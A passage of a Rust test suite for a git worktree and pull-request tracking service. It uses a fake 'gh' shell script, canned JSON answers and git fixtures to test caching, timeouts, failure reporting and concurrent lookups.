        &kept_dir,
        &["worktree", "add", "--detach", seen.to_str().unwrap()],
    );

    let created = next_event(&mut events).await;
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["repo_id"], kept.id);
    assert_eq!(next_event(&mut events).await.kind, "changed");
    tokio::time::sleep(Duration::from_millis(400)).await;
    assert_eq!(kinds(&mut events), Vec::<String>::new());
}

#[test]
fn a_worktree_git_is_still_creating_is_not_remembered_yet() {
    let entries = porcelain::parse(
        "worktree /repo\nHEAD 1111111111111111111111111111111111111111\nbranch refs/heads/main\n\n\
         worktree /half\nHEAD 1111111111111111111111111111111111111111\ndetached\nlocked initializing\n\n\
         worktree /kept\nHEAD 1111111111111111111111111111111111111111\nbranch refs/heads/a\nlocked on purpose\n\n",
    );
    let paths: Vec<String> = known(&entries)
        .into_iter()
        .map(|worktree| worktree.path)
        .collect();
    assert_eq!(paths, ["/repo", "/kept"]);
}

/// A script that stands in for `gh`: it prints the canned answers in its
/// folder and notes every time it is run. While a file named `gate` is
/// there it waits before answering, and with one named `stuck` it never
/// answers (as the program the daemon started, so stopping it leaves
/// nothing behind).
struct FakeGh {
    dir: PathBuf,
}

impl FakeGh {
    /// Makes the fixture's service ask this instead of `gh`.
    fn install(fx: &mut Fixture, open: &str, past: &str) -> Self {
        Self::install_with(fx, open, past, |_| {})
    }

    fn install_with(
        fx: &mut Fixture,
        open: &str,
        past: &str,
        adjust: impl FnOnce(&mut pulls::Options),
    ) -> Self {
        let dir = fx.root.join("fake-gh");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("gh.sh"),
            r#"dir=$(dirname "$0")
echo "$PWD|$GH_PROMPT_DISABLED$GH_NO_UPDATE_NOTIFIER|${GH_REPO-unset}|$*" >> "$dir/calls"
if [ -f "$dir/stuck" ]; then exec sleep 30; fi
i=0
while [ -f "$dir/gate" ] && [ "$i" -lt 3000 ]; do sleep 0.01; i=$((i+1)); done
if [ -f "$dir/fail" ]; then cat "$dir/fail" >&2; exit 1; fi
case "$*" in
  *"--state open"*) cat "$dir/open.json" ;;
  *) cat "$dir/past.json" ;;
esac
"#,
        )
        .unwrap();
        std::fs::write(dir.join("open.json"), open).unwrap();
        std::fs::write(dir.join("past.json"), past).unwrap();
        // Run through the shell rather than made executable: a file that was
        // just written cannot always be executed straight away when other
        // tests are starting processes at the same moment.
        let mut options = pulls::Options {
            program: "/bin/sh".into(),
            leading: vec![dir.join("gh.sh").into()],
            timeout: Duration::from_secs(30),
            keep: Duration::from_secs(3600),
            keep_unavailable: Duration::from_secs(3600),
            keep_good: Duration::from_secs(3600),
            git_timeout: Duration::from_secs(30),
        };
        adjust(&mut options);
        fx.service.pulls = pulls::Lookup::new(options);
        Self { dir }
    }

    fn calls(&self) -> Vec<String> {
        std::fs::read_to_string(self.dir.join("calls"))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect()
    }

    /// How many times pull requests were looked up: `gh` runs twice for each.
    fn lookups(&self) -> usize {
        let calls = self.calls().len();
        assert_eq!(calls % 2, 0, "gh is always run in pairs");
        calls / 2
    }

    /// Waits until `gh` has been started `calls` times.
    async fn started(&self, calls: usize) {
        tokio::time::timeout(Duration::from_secs(30), async {
            while self.calls().len() < calls {
                tokio::time::sleep(Duration::from_millis(2)).await;
            }
        })
        .await
        .expect("gh is started");
    }

    fn set(&self, file: &str, text: &str) {
        std::fs::write(self.dir.join(file), text).unwrap();
    }

    fn unset(&self, file: &str) {
        std::fs::remove_file(self.dir.join(file)).unwrap();
    }
}

#[tokio::test]
async fn the_checks_of_one_pull_request_are_counted() {
    let mut fx = Fixture::new();
    let check = |name: &str, status: &str, conclusion: &str, started: &str| {
        format!(
            r#"{{"__typename":"CheckRun","name":"{name}","workflowName":"CI","status":"{status}","conclusion":"{conclusion}","startedAt":"{started}"}}"#
        )
    };
    let list = [
        // Run again since: only the newer one counts.
        check("Rust", "COMPLETED", "FAILURE", "2026-12-31T06:00:00Z"),
        check("Rust", "IN_PROGRESS", "", "2026-12-31T07:00:00Z"),
        check("Web", "COMPLETED", "SUCCESS", "2026-12-31T06:00:00Z"),
        check("Lint", "COMPLETED", "FAILURE", "2026-12-31T06:00:00Z"),
        check("Mac", "COMPLETED", "SKIPPED", "2026-12-31T06:00:00Z"),
        r#"{"__typename":"StatusContext","context":"deploy","state":"PENDING"}"#.into(),
    ]
    .join(",");
    let answer = format!(r#"{{"number":12,"statusCheckRollup":[{list}]}}"#);
    let gh = FakeGh::install(&mut fx, "", &answer);
    let dir = fx.root.clone();
    let counts = PullStepChecks {
        total: 5,
        pending: 2,
        failed: 1,
    };
    let read = fx.service.pull_checks(&dir, Some("12")).await;
    assert_eq!(read, Ok((12, Some(counts))));
    fx.service.pull_checks(&dir, None).await.unwrap();
    let asked: Vec<String> = gh
        .calls()
        .iter()
        .map(|call| call.rsplit('|').next().unwrap().to_string())
        .collect();
    assert_eq!(
        asked,
        [
            "pr view 12 --json number,statusCheckRollup",
            "pr view --json number,statusCheckRollup",
        ]
    );

    gh.set("past.json", r#"{"number":12,"statusCheckRollup":[]}"#);
    assert_eq!(fx.service.pull_checks(&dir, None).await, Ok((12, None)));
    gh.set("past.json", "Welcome to GitHub CLI!");
    assert!(fx.service.pull_checks(&dir, None).await.is_err());
    gh.set("fail", "no pull requests found for branch \"main\"");
    let failed = fx.service.pull_checks(&dir, None).await.unwrap_err();
    assert!(failed.contains("no pull requests found"), "{failed}");
}

#[tokio::test]
async fn checks_that_gh_does_not_answer_for_are_given_up() {
    let mut fx = Fixture::new();
    let gh = FakeGh::install_with(&mut fx, "", "", |options| {
        options.timeout = Duration::from_millis(50);
    });
    gh.set("stuck", "");
    let read = fx.service.pull_checks(&fx.root, Some("12")).await;
    assert_eq!(read, Err("gh did not answer in time".to_string()));
}

/// Asks the real `gh` about a real pull request, read-only. By hand:
/// `WORKSPACE_REAL_PULL=<address> cargo test -p workspace-core --lib real_gh -- --ignored`.
#[tokio::test]
#[ignore = "needs gh and the network; does nothing without WORKSPACE_REAL_PULL"]
async fn the_real_gh_counts_the_checks_of_a_real_pull_request() {
    let Ok(pull) = std::env::var("WORKSPACE_REAL_PULL") else {
        return;
    };
    let fx = Fixture::new();
    let (number, checks) = fx.service.pull_checks(&fx.root, Some(&pull)).await.unwrap();
    println!("#{number}: {checks:?}");
    assert!(pull.ends_with(&number.to_string()));
}

fn open_pull(number: u64, branch: &str) -> String {
    format!(
        r#"{{"autoMergeRequest":null,"headRefName":"{branch}","headRefOid":"0000000000000000000000000000000000000000","isCrossRepository":false,"isDraft":false,"mergeable":"MERGEABLE","number":{number},"reviewDecision":"APPROVED","state":"OPEN","statusCheckRollup":[{{"__typename":"CheckRun","conclusion":"","name":"Rust","status":"IN_PROGRESS","workflowName":"CI"}}],"title":"Pull {number}","url":"https://github.com/o/r/pull/{number}"}}"#
    )
}

fn past_pull(number: u64, state: &str, branch: &str, head: &str) -> String {
    format!(
        r#"{{"headRefName":"{branch}","headRefOid":"{head}","isCrossRepository":false,"isDraft":false,"number":{number},"state":"{state}","title":"Pull {number}","url":"https://github.com/o/r/pull/{number}"}}"#
    )
}

async fn pulls_of(fx: &Fixture, repo: &Repo, fresh: bool) -> RepoPulls {
    let mut all = fx.service.pulls(Some(&repo.id), fresh).await.unwrap();
    assert_eq!(all.len(), 1);
    all.remove(0)
}

#[tokio::test]
async fn each_worktree_on_a_branch_gets_its_pull_request() {
    let mut fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let head = git(&dir, &["rev-parse", "HEAD"]);
    let feature = fx.service.create(create(&repo, "feat/x")).await.unwrap();
    let quiet = fx.service.create(create(&repo, "quiet")).await.unwrap();
    let detached = fx.root.join("detached");
    git(
        &dir,
        &[
            "worktree",
            "add",
            "--quiet",
            "--detach",
            detached.to_str().unwrap(),
        ],
    );
    let gh = FakeGh::install(
        &mut fx,
        &format!("[{}]", open_pull(5, "feat/x")),
        // The second answer repeats the open one, which is not used twice.
        &format!(
            "[{},{},{}]",
            past_pull(5, "OPEN", "feat/x", &head),
            past_pull(2, "MERGED", "main", &head),
            past_pull(1, "CLOSED", "quiet", "an-older-commit"),
        ),
    );

    let found = pulls_of(&fx, &repo, false).await;
    assert_eq!(found.repo, repo.id);
    assert_eq!(found.unavailable, None);
    assert_eq!(found.pulls.len(), 2, "{:?}", found.pulls);
    assert!(!found.pulls.iter().any(|pull| pull.path == quiet.path));

    let main = &found.pulls[0];
    assert_eq!(
        (main.path.as_str(), main.branch.as_str()),
        (dir.to_str().unwrap(), "main")
    );
    assert_eq!((main.pull.number, main.pull.state), (2, PullState::Merged));
    assert_eq!(main.pull.checks, PullChecks::None);

    let feat = &found.pulls[1];
    assert_eq!(
        (feat.path.as_str(), feat.branch.as_str()),
        (feature.path.as_str(), "feat/x")
    );
    assert_eq!(
        feat.pull,
        PullRequest {
            number: 5,
            title: "Pull 5".into(),
            url: "https://github.com/o/r/pull/5".into(),
            state: PullState::Open,
            draft: false,
            checks: PullChecks::Pending,
            auto_merge: false,
            conflicts: false,
            review: Some(PullReview::Approved),
        }
    );

    // Run in the repository, unattended, and never for one fixed repository.
    let mut calls = gh.calls();
    calls.sort();
    let fields = "number,title,url,state,isDraft,headRefName,headRefOid,isCrossRepository";
    assert_eq!(
        calls,
        vec![
            format!("{}|11|unset|pr list --state all --limit 100 --json {fields}", dir.display()),
            format!(
                "{}|11|unset|pr list --state open --limit 100 --json {fields},mergeable,reviewDecision,statusCheckRollup,autoMergeRequest,headRepositoryOwner",
                dir.display()
            ),
        ]
    );
}

#[tokio::test]
async fn gh_is_asked_once_until_the_answer_is_old_or_a_fresh_one_is_wanted() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install(&mut fx, &format!("[{}]", open_pull(7, "later")), "[]");

    assert!(pulls_of(&fx, &repo, false).await.pulls.is_empty());
    assert_eq!(gh.lookups(), 1);

    // A worktree made afterwards is matched against the answer already here.
    let later = fx.service.create(create(&repo, "later")).await.unwrap();
    let found = pulls_of(&fx, &repo, false).await;
    assert_eq!(found.pulls.len(), 1);
    assert_eq!(
        (found.pulls[0].path.as_str(), found.pulls[0].pull.number),
        (later.path.as_str(), 7)
    );
    assert_eq!(gh.lookups(), 1);

    gh.set("open.json", "[]");
    assert_eq!(pulls_of(&fx, &repo, false).await.pulls.len(), 1);
    assert!(pulls_of(&fx, &repo, true).await.pulls.is_empty());
    assert_eq!(gh.lookups(), 2);
    assert!(pulls_of(&fx, &repo, false).await.pulls.is_empty());
    assert_eq!(gh.lookups(), 2, "the fresh answer is the kept one now");

    // Removing the repository drops what was kept about it.
    assert_eq!(fx.service.pulls.kept(), 1);
    fx.service.remove_repo(&repo.id).unwrap();
    assert_eq!(fx.service.pulls.kept(), 0);
    assert!(matches!(
        fx.service.pulls(Some(&repo.id), false).await,
        Err(Error::NotFound(_))
    ));
}

#[tokio::test]
async fn an_old_answer_is_returned_at_once_and_replaced_in_the_background() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install_with(&mut fx, "[]", "[]", |options| {
        options.keep = Duration::ZERO;
    });
    // Nothing is known the first time: that call waits for gh.
    assert!(pulls_of(&fx, &repo, false).await.pulls.is_empty());
    assert_eq!(gh.lookups(), 1);

    // gh now has more to say, and takes its time saying it.
    gh.set("open.json", &format!("[{}]", open_pull(7, "main")));
    gh.set("gate", "");
    assert!(pulls_of(&fx, &repo, false).await.pulls.is_empty());
    gh.started(4).await;
    assert!(
        pulls_of(&fx, &repo, false).await.pulls.is_empty(),
        "still the old answer, without waiting"
    );
    gh.unset("gate");
    fx.service.pulls.idle().await;
    assert_eq!(gh.lookups(), 2, "one lookup behind both calls");

    assert_eq!(pulls_of(&fx, &repo, false).await.pulls[0].pull.number, 7);
    fx.service.pulls.idle().await;
}

#[tokio::test]
async fn calls_that_arrive_together_share_one_lookup_even_fresh_ones() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install(&mut fx, &format!("[{}]", open_pull(3, "main")), "[]");
    // gh answers only once every call has arrived.
    gh.set("gate", "");

    let (a, b, c, ()) = tokio::join!(
        pulls_of(&fx, &repo, false),
        pulls_of(&fx, &repo, true),
        pulls_of(&fx, &repo, true),
        async {
            gh.started(2).await;
            gh.unset("gate");
        },
    );
    for found in [a, b, c] {
        assert_eq!(found.pulls.len(), 1);
        assert_eq!(found.pulls[0].pull.number, 3);
    }
    assert_eq!(gh.lookups(), 1);
}

#[tokio::test]
async fn a_repository_removed_while_gh_runs_leaves_nothing_kept() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install(&mut fx, &format!("[{}]", open_pull(3, "main")), "[]");
    gh.set("gate", "");

    let (found, ()) = tokio::join!(pulls_of(&fx, &repo, false), async {
        gh.started(2).await;
        fx.service.remove_repo(&repo.id).unwrap();
        assert_eq!(fx.service.pulls.kept(), 0);
        gh.unset("gate");
    });
    assert_eq!(found.unavailable, None);
    assert_eq!(found.pulls.len(), 1, "the call under way is still answered");
    assert_eq!(
        fx.service.pulls.kept(),
        0,
        "what that lookup kept is dropped with the repository"
    );
}

#[tokio::test]
async fn a_repository_removed_during_a_lookup_in_the_background_leaves_nothing_kept() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install_with(&mut fx, "[]", "[]", |options| {
        options.keep = Duration::ZERO;
    });
    pulls_of(&fx, &repo, false).await;
    gh.set("gate", "");
    pulls_of(&fx, &repo, false).await;
    gh.started(4).await;
    fx.service.remove_repo(&repo.id).unwrap();
    // The lookup in the background is the only one holding it now.
    gh.unset("gate");
    tokio::time::timeout(Duration::from_secs(30), async {
        while gh.lookups() < 2 || fx.service.pulls.kept() > 0 {
            tokio::time::sleep(Duration::from_millis(2)).await;
        }
    })
    .await
    .expect("nothing is kept once the lookup ends");
}

#[tokio::test]
async fn a_failing_gh_makes_the_repository_unavailable_with_its_reason() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install(&mut fx, &format!("[{}]", open_pull(3, "main")), "[]");
    gh.set(
        "fail",
        "\nHTTP 502: Bad Gateway (https://api.github.com/graphql)\nmore detail\n",
    );

    let found = pulls_of(&fx, &repo, false).await;
    assert!(found.pulls.is_empty());
    assert_eq!(
        found.unavailable.as_deref(),
        Some("HTTP 502: Bad Gateway (https://api.github.com/graphql)")
    );

    // The failure is kept too, so a panel that asks often does not run gh
    // each time; asking for a fresh answer tries again.
    gh.unset("fail");
    assert!(pulls_of(&fx, &repo, false).await.unavailable.is_some());
    assert_eq!(gh.lookups(), 1);
    let found = pulls_of(&fx, &repo, true).await;
    assert_eq!(found.unavailable, None);
    assert_eq!(found.pulls.len(), 1);
}

#[tokio::test]
async fn an_answer_that_is_not_a_list_is_a_reason_too() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let _gh = FakeGh::install(&mut fx, "Welcome to GitHub CLI!", "[]");
    assert_eq!(
        pulls_of(&fx, &repo, false).await.unavailable.as_deref(),
        Some("gh printed something other than a list of pull requests")
    );
}

#[tokio::test]
async fn a_failure_after_a_good_answer_keeps_the_pull_requests_on_show() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install(&mut fx, &format!("[{}]", open_pull(3, "main")), "[]");
    assert_eq!(pulls_of(&fx, &repo, false).await.pulls.len(), 1);

    gh.set(
        "fail",
        "HTTP 502: Bad Gateway (https://api.github.com/graphql)\n",
    );
    // Even when a fresh answer was asked for and gh could not give one.
    let found = pulls_of(&fx, &repo, true).await;
    assert_eq!(found.unavailable, None);
    assert_eq!(found.pulls[0].pull.number, 3);
    assert_eq!(gh.lookups(), 2);

    // And gh is left alone for a while after failing.
    let found = pulls_of(&fx, &repo, false).await;
    assert_eq!((found.pulls.len(), found.unavailable), (1, None));
    fx.service.pulls.idle().await;
    assert_eq!(gh.lookups(), 2);

    // Once gh answers again, its answer replaces the kept one.
    gh.unset("fail");
    gh.set("open.json", "[]");
    assert!(pulls_of(&fx, &repo, true).await.pulls.is_empty());
}

#[tokio::test]
async fn a_good_answer_stands_in_for_failures_only_so_long() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install_with(
        &mut fx,
        &format!("[{}]", open_pull(3, "main")),
        "[]",
        |options| options.keep_good = Duration::ZERO,
    );
    assert_eq!(pulls_of(&fx, &repo, false).await.pulls.len(), 1);

    gh.set("fail", "HTTP 502: Bad Gateway\n");
    let found = pulls_of(&fx, &repo, true).await;
    assert!(found.pulls.is_empty());
    assert_eq!(found.unavailable.as_deref(), Some("HTTP 502: Bad Gateway"));
}

#[tokio::test]
async fn a_missing_gh_is_a_reason_not_an_error() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;

    let missing = fx.root.join("no-such-program");
    fx.service.pulls = pulls::Lookup::new(pulls::Options {
        program: missing.into(),
        ..pulls::Options::default()
    });
    let found = pulls_of(&fx, &repo, false).await;
    assert!(found.pulls.is_empty());
    assert_eq!(found.unavailable.as_deref(), Some("gh is not installed"));
}

#[tokio::test]
#[ignore = "slow"]
async fn a_stuck_gh_is_stopped_and_is_a_reason_not_an_error() {
    let mut fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install_with(&mut fx, "[]", "[]", |options| {
        options.timeout = Duration::from_millis(50);
    });
    gh.set("stuck", "");
    assert_eq!(
        pulls_of(&fx, &repo, false).await.unavailable.as_deref(),
        Some("gh did not answer in time")
    );
}

#[tokio::test]
async fn a_repository_git_is_stuck_in_is_unavailable_without_asking_gh() {
    let mut fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let gh = FakeGh::install_with(&mut fx, "[]", "[]", |options| {
        options.git_timeout = Duration::from_millis(50);
    });
    get_git_stuck(&dir);
    let found = pulls_of(&fx, &repo, false).await;
    assert!(found.pulls.is_empty());
    assert_eq!(
        found.unavailable.as_deref(),
        Some("git did not finish in time")
    );
    assert!(gh.calls().is_empty());
}

#[tokio::test]
async fn a_forks_pull_request_is_found_through_the_branchs_config() {
    let mut fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    // As `gh pr checkout` leaves a fork's pull request from its `main`.
    let theirs = fx.service.create(create(&repo, "them/main")).await.unwrap();
    let fork = "https://github.com/Them/alpha.git";
    for (name, value) in [
        ("remote", fork),
        ("pushRemote", fork),
        ("merge", "refs/heads/main"),
    ] {
        git(
            &dir,
            &["config", &format!("branch.them/main.{name}"), value],
        );
    }
    // Its head on GitHub is not the commit here: something was added locally.
    let pull = open_pull(9, "main").replace(
        r#""isCrossRepository":false"#,
        r#""isCrossRepository":true,"headRepositoryOwner":{"id":"x","login":"them"}"#,
    );
    let _gh = FakeGh::install(&mut fx, &format!("[{pull}]"), "[]");

    let found = pulls_of(&fx, &repo, false).await;
    assert_eq!(found.unavailable, None);
    assert_eq!(found.pulls.len(), 1, "{:?}", found.pulls);
    assert_eq!(
        (found.pulls[0].path.as_str(), found.pulls[0].pull.number),
        (theirs.path.as_str(), 9),
        "not the main worktree, whose branch is only called the same"
    );
}

#[tokio::test]
async fn gh_is_not_run_without_a_branch_and_one_broken_repository_hides_no_other() {
    let mut fx = Fixture::new();
    let (detached, first) = fx.registered("detached").await;
    git(&detached, &["checkout", "--quiet", "--detach"]);
    let gh = FakeGh::install(&mut fx, &format!("[{}]", open_pull(3, "main")), "[]");

    let found = pulls_of(&fx, &first, true).await;
    assert_eq!((found.pulls.len(), found.unavailable), (0, None));
    assert!(gh.calls().is_empty(), "nothing to ask gh about");

    let (gone, second) = fx.registered("gone").await;
    let (_dir, third) = fx.registered("fine").await;
    std::fs::remove_dir_all(&gone).unwrap();

    let all = fx.service.pulls(None, false).await.unwrap();
    assert_eq!(
        all.iter()
            .map(|pulls| pulls.repo.as_str())
            .collect::<Vec<_>>(),
        vec![first.id.as_str(), second.id.as_str(), third.id.as_str()]
    );
    assert!(all[1].pulls.is_empty());
    assert!(all[1].unavailable.is_some());
    assert_eq!(all[2].unavailable, None);
    assert_eq!(all[2].pulls[0].pull.number, 3);
    assert_eq!(gh.lookups(), 1, "only the repository that could be read");
}

#[tokio::test]
async fn forgetting_removed_repositories_keeps_what_the_others_had() {
    let fx = Fixture::new();
    let (_kept_dir, kept) = fx.registered("kept").await;
    let (_gone_dir, gone) = fx.registered("gone").await;
    fx.service.remove_repo(&gone.id).unwrap();
    // A look that was under way when it was removed remembers it again.
    fx.service.inner.seen(&gone.id);

    // Judged by the list of repositories as it is, not by an earlier copy:
    // a repository added in between would lose what `add_repo` remembered.
    fx.service.inner.forget_removed();
    {
        let seen = fx.service.inner.lock_seen();
        assert!(seen.contains_key(&kept.id));
        assert!(!seen.contains_key(&gone.id));
    }
    assert!(fx.service.inner.seen(&kept.id).lock().await.is_some());
}

#[tokio::test]
async fn a_worktree_git_made_before_failing_is_announced_as_the_apps() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    // A hook that fails once the worktree is there: git exits with its code.
    // Written by a shell, not by this process: see `FakeGh::install_with`.
    let hooks = fx.root.join("hooks");
    let wrote = Command::new("/bin/sh")
        .args([
            "-c",
            r#"mkdir -p "$1" && printf '#!/bin/sh\nexit 3\n' > "$1/post-checkout" && chmod +x "$1/post-checkout""#,
            "sh",
        ])
        .arg(&hooks)
        .status()
        .unwrap();
    assert!(wrote.success());
    git(&dir, &["config", "core.hooksPath", hooks.to_str().unwrap()]);
    let mut events = fx.ctx.events.subscribe();

    // The caller is told what git said, and the worktree that is there all
    // the same is announced as the app's, and is one of its workspaces.
    let failure = fx.service.create(create(&repo, "hooked")).await;
    assert!(matches!(failure, Err(Error::Invalid(_))), "{failure:?}");
    let made = fx
        .service
        .worktrees(&repo.id)
        .await
        .unwrap()
        .into_iter()
        .find(|worktree| worktree.branch.as_deref() == Some("hooked"))
        .expect("git made the worktree before failing");
    assert!(Path::new(&made.path).join("README.md").is_file());
    assert!(made.shown);

    let created = events.try_recv().unwrap();
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["path"], json!(made.path));
    assert_eq!(created.payload["origin"], "app");
    assert_eq!(events.try_recv().unwrap().kind, "changed");

    // A failure that made nothing is still a failure: the path is taken,
    // and the worktree there is not a new one.
    let message = invalid(
        fx.service
            .create(CreateWorktree {
                path: Some(made.path.clone()),
                ..create(&repo, "second")
            })
            .await
            .unwrap_err(),
    );
    assert!(message.contains("already exists"), "{message}");
    assert_eq!(kinds(&mut events), Vec::<String>::new());
}

#[test]
fn a_created_worktree_is_returned_even_when_it_cannot_be_listed_afterwards() {
    let repo = Repo {
        id: "id".into(),
        name: "alpha".into(),
        path: "/code/alpha".into(),
    };
    let path = Path::new("/code/alpha-feature");
    let listed = |path: &str| Worktree {
        repo: repo.id.clone(),
        path: path.into(),
        branch: Some("feature".into()),
        head: Some("1111111111111111111111111111111111111111".into()),
        detached: false,
        bare: false,
        locked: false,
        prunable: false,
        main: false,
        dirty: true,
        shown: true,
        workspace: None,
        setup: None,
    };

    // From the list when there is one.
    let found = created(
        Ok(vec![listed("/code/alpha"), listed("/code/alpha-feature")]),
        &repo,
        path,
        "feature",
    )
    .unwrap();
    assert_eq!(found, listed("/code/alpha-feature"));

    // From the request when the list could not be read: it was created.
    let found = created(
        Err(Error::other("git did not finish in time")),
        &repo,
        path,
        "feature",
    )
    .unwrap();
    // Not yet marked as shown: `create` does that for what it returns.
    assert_eq!(
        found,
        Worktree {
            head: None,
            dirty: false,
            shown: false,
            ..listed("/code/alpha-feature")
        }
    );

    // Listed without it.
    let missing = created(Ok(vec![listed("/code/alpha")]), &repo, path, "x");
    assert!(matches!(missing, Err(Error::Other(_))));
}

#[tokio::test]
async fn a_worktree_whose_changes_cannot_be_read_in_time_counts_as_clean() {
    let fx = Fixture::new();
    let dir = fx.repo("alpha");
    std::fs::write(dir.join("untracked.txt"), "new\n").unwrap();
    assert!(uncommitted::is_dirty(&dir, uncommitted::LIMIT).await);
    get_git_stuck(&dir);
    assert!(!uncommitted::is_dirty(&dir, Duration::from_millis(50)).await);
}

#[tokio::test]
async fn listings_asked_for_together_look_for_changes_once() {
    let fx = manual();
    let dir = fx.repo("alpha");
    fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    std::fs::write(dir.join("untracked.txt"), "new\n").unwrap();

    let looks = fx.service.inner.looks.clone();
    let all = looks.turns.available_permits() as u32;
    let busy = looks.turns.acquire_many(all).await.unwrap();
    let both = futures_util::future::join(fx.service.list(None), fx.service.list(None));
    tokio::pin!(both);
    let second = Duration::from_secs(1);
    assert!(tokio::time::timeout(second, &mut both).await.is_err());
    assert_eq!(looks.waiting.lock().unwrap().len(), 1);

    drop(busy);
    let (first, second) = both.await;
    assert!(first.unwrap()[0].worktrees[0].dirty);
    assert!(second.unwrap()[0].worktrees[0].dirty);
}

/// The first `git status` has looked at the files and is still running when one
/// of them changes. Its answer is right for who asked before the change only.
#[cfg(unix)]
#[tokio::test]
async fn who_asks_while_git_is_looking_hears_of_a_change_it_missed() {
    use std::os::unix::fs::OpenOptionsExt;

    let fx = manual();
    let dir = fx.repo("alpha");
    // Git reads this after it has compared the files, and waits for it.
    let excludes = dir.join(".git/info/exclude");
    std::fs::create_dir_all(excludes.parent().unwrap()).unwrap();
    let _ = std::fs::remove_file(&excludes);
    let made = Command::new("mkfifo").arg(&excludes).status().unwrap();
    assert!(made.success());

    let looks = looks::Looks::new();
    let first = looks.is_dirty(&dir);
    let second = looks.is_dirty(&dir);
    tokio::pin!(first, second);
    assert!(futures_util::poll!(&mut first).is_pending());
    let git_waits = async {
        loop {
            // Works only once git has the other end open.
            let mut open = std::fs::OpenOptions::new();
            open.write(true).custom_flags(libc::O_NONBLOCK);
            match open.open(&excludes) {
                Ok(pipe) => break pipe,
                Err(_) => tokio::time::sleep(Duration::from_millis(2)).await,
            }
        }
    };
    let pipe = tokio::time::timeout(Duration::from_secs(4), git_waits).await;
    let pipe = pipe.expect("git never got to its excludes");

    std::fs::write(dir.join("README.md"), "changed\n").unwrap();
    assert!(futures_util::poll!(&mut second).is_pending());
    // Nothing for the next one to wait for; then let the first one go on.
    let empty = dir.join(".git/info/empty");
    std::fs::write(&empty, "").unwrap();
    std::fs::rename(&empty, &excludes).unwrap();
    drop(pipe);

    assert!(!first.await, "it had looked before the change");
    assert!(
        second.await,
        "it was given the answer from before the change"
    );
}

/// Also those that do not ask for changes, which a window does all the time.
#[tokio::test]
async fn lists_asked_for_together_run_git_once_for_a_repository() {
    let fx = manual();
    let dir = fx.repo("alpha");
    fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();

    let listings = fx.service.inner.listings.clone();
    let all = listings.turns.available_permits() as u32;
    let busy = listings.turns.acquire_many(all).await.unwrap();
    let ask = || fx.service.list_with(None, Changes::Skip);
    let both = futures_util::future::join(ask(), ask());
    tokio::pin!(both);
    let second = Duration::from_secs(1);
    assert!(tokio::time::timeout(second, &mut both).await.is_err());
    let answer = listings.lock().values().next().cloned().unwrap();
    // The one in the list, this one, and one for each who asked.
    assert_eq!(answer.strong_count(), Some(4));

    // Made while they wait: git has not been asked yet, so both have it.
    git(&dir, &["worktree", "add", "-q", "-b", "late", "../late"]);
    drop(busy);
    let (first, second) = both.await;
    assert_eq!(first.unwrap()[0].worktrees.len(), 2);
    assert_eq!(second.unwrap()[0].worktrees.len(), 2);
    assert!(listings.lock().is_empty());
}

#[tokio::test]
async fn a_shared_listing_that_fails_says_why() {
    let fx = manual();
    let dir = fx.repo("alpha");
    let repo = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    std::fs::remove_dir_all(&dir).unwrap();
    let direct = list_entries(&dir).await.unwrap_err();
    let shared = fx.service.worktrees(&repo.id).await.unwrap_err();
    assert!(matches!(shared, Error::Invalid(_)), "{shared:?}");
    assert_eq!(shared.to_string(), direct.to_string());
}

// ---------------------------------------------------------------------------
// One repository is one entry, a worktree is told from a later one at the
// same path, and the watcher sees more than worktrees coming and going.

/// Neither watches nor polls: the test decides when a repository is looked at.
fn manual() -> Fixture {
    Fixture::with(watch::Options {
        quiet: Duration::from_millis(20),
        poll: Duration::from_secs(3600),
        watch: false,
    })
}

async fn look_now(fx: &Fixture, repo: &Repo) {
    let seen = fx.service.inner.seen(&repo.id);
    let mut seen = seen.lock().await;
    fx.service
        .inner
        .look(repo, &mut seen, None)
        .await
        .expect("git lists the worktrees");
}

/// The look the service takes when it starts is over before a repository can
/// be added, however late its task runs. A second one, at a moment nobody
/// chose, would announce what the test (or an agent) is just making.
#[tokio::test]
async fn the_first_look_does_not_reach_a_repository_added_later() {
    // Keeps the runtime busy before the service's own tasks get their turn.
    tokio::spawn(async { std::thread::sleep(Duration::from_millis(50)) });
    let fx = manual();
    let (dir, _) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    git(
        &dir,
        &["worktree", "add", "--detach", path.to_str().unwrap()],
    );
    let mut events = fx.ctx.events.subscribe();

    tokio::time::sleep(Duration::from_millis(500)).await;
    assert_eq!(kinds(&mut events), Vec::<String>::new());
}

/// `git worktree remove X && git worktree add X` between two looks (inside
/// one quiet period, or one poll when nothing is watched) is a different
/// worktree at the same path. Whoever is linked to the old one must be told
/// it went away.
#[tokio::test]
async fn a_worktree_replaced_at_the_same_path_between_looks_is_removed_and_created() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    let path_text = path.to_str().unwrap();
    git(&dir, &["worktree", "add", "-b", "one", path_text]);
